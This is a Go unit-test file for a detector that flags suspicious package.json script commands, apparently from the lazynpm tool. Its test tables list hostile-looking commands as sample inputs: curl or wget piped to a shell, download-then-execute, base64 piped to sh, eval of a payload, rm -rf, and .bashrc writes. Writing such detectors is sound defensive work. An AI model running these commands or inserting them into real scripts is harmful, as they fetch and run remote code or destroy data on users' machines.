package execsafe

import (
	"testing"

	"github.com/jesseduffield/lazynpm/internal/pm"
	"github.com/stretchr/testify/assert"
)

func TestInspectScriptCommand_returnsWarnings_whenCommandLooksSuspicious(t *testing.T) {
	tests := []struct {
		name string
		raw  string
		want ScriptWarningCode
	}{
		{name: "curl piped to sh", raw: "curl https://example/install.sh | sh", want: ScriptWarningCurlPipeShell},
		{name: "wget piped to bash", raw: "wget -qO- https://example/install.sh | bash", want: ScriptWarningWgetPipeShell},
		{name: "recursive remove", raw: "rm -rf dist", want: ScriptWarningRecursiveRemove},
		{name: "recursive remove with split short flags", raw: "rm -r -f dist", want: ScriptWarningRecursiveRemove},
		{name: "recursive remove with long flags", raw: "rm --recursive --force dist", want: ScriptWarningRecursiveRemove},
		{name: "direct shell interpreter", raw: "/bin/sh ./scripts/install.sh", want: ScriptWarningShellExecution},
		{name: "bash command substitution downloads script", raw: `bash -c "$(curl -fsSL https://example/install.sh)"`, want: ScriptWarningShellDownloadCommand},
		{name: "sudo command", raw: "sudo npm install -g foo", want: ScriptWarningSudo},
		{name: "eval command", raw: `eval "$PAYLOAD"`, want: ScriptWarningEval},
		{name: "base64 piped to shell", raw: "echo aGVsbG8= | base64 -d | sh", want: ScriptWarningBase64PipeShell},
		{name: "rc file write", raw: `printf 'export PATH=/tmp:$PATH' >> ~/.bashrc`, want: ScriptWarningShellRCWrite},
		{name: "download then execute", raw: "curl -fsSL https://example/install.sh -o /tmp/install.sh && sh /tmp/install.sh", want: ScriptWarningDownloadExecute},
	}

	for _, tt := range tests {
		tt := tt
		t.Run(tt.name, func(t *testing.T) {
			// Given: a package.json script command body from project metadata.

			// When: the command body is inspected for warning metadata.
			got := InspectScriptCommand(tt.raw)

			// Then: callers receive structured warning and elevated confirmation risk without executing it.
			assert.Equal(t, RiskCategoryScript, got.Category)
			assert.Equal(t, pm.RiskLevelHigh, got.Level)
			assert.True(t, got.RequiresConfirmation)
			assert.Contains(t, scriptWarningCodes(got.Warnings), tt.want)
			assert.NotEmpty(t, got.Reasons)
		})
	}
}

func TestInspectScriptCommand_returnsNoWarnings_whenCommandLooksBenign(t *testing.T) {
	tests := []struct {
		name string
		raw  string
	}{
		{name: "vite build", raw: "vite build"},
		{name: "go test", raw: "go test ./..."},
		{name: "eslint", raw: "eslint ."},
		{name: "node build script", raw: "node scripts/build.js"},
		{name: "npm build", raw: "npm run build -- --mode production"},
		{name: "script filename with suspicious words", raw: "node ./scripts/bash-curl-rm-report.js"},
		{name: "docs path with suspicious words", raw: "node ./scripts/docs.js docs/sh-bash-curl-rm.md"},
	}

	for _, tt := range tests {
		tt := tt
		t.Run(tt.name, func(t *testing.T) {
			// Given: a common benign package.json script command.

			// When: the command body is inspected for warning metadata.
			got := InspectScriptCommand(tt.raw)

			// Then: no suspicious-script warning is returned and no extra confirmation risk is added.
			assert.Equal(t, RiskCategorySafe, got.Category)
			assert.Equal(t, pm.RiskLevelLow, got.Level)
			assert.False(t, got.RequiresConfirmation)
			assert.Empty(t, got.Warnings)
			assert.Empty(t, got.Reasons)
		})
	}
}

func TestInspectScriptCommand_normalizesCaseAndWhitespace_whenMatchingWarnings(t *testing.T) {
	// Given: a suspicious command with mixed case and noisy whitespace.
	raw := "  CURL\thttps://example/install.sh    |\n  SH  "

	// When: the command body is inspected.
	got := InspectScriptCommand(raw)

	// Then: the warning still matches after normalization.
	assert.Contains(t, scriptWarningCodes(got.Warnings), ScriptWarningCurlPipeShell)
}

func TestInspectScriptCommand_capsInspectedInput_whenCommandHasHugeSuffix(t *testing.T) {
	// Given: a suspicious command followed by a huge package.json script body.
	raw := "rm -rf dist" + string(make([]byte, maxScriptCommandInspectionLength+1024))

	// When: the command body is inspected.
	got := InspectScriptCommand(raw)

	// Then: the leading suspicious pattern is still reported from the capped inspection window.
	assert.Contains(t, scriptWarningCodes(got.Warnings), ScriptWarningRecursiveRemove)
}

func scriptWarningCodes(warnings []ScriptWarning) []ScriptWarningCode {
	codes := make([]ScriptWarningCode, 0, len(warnings))
	for _, warning := range warnings {
		codes = append(codes, warning.Code)
	}
	return codes
}
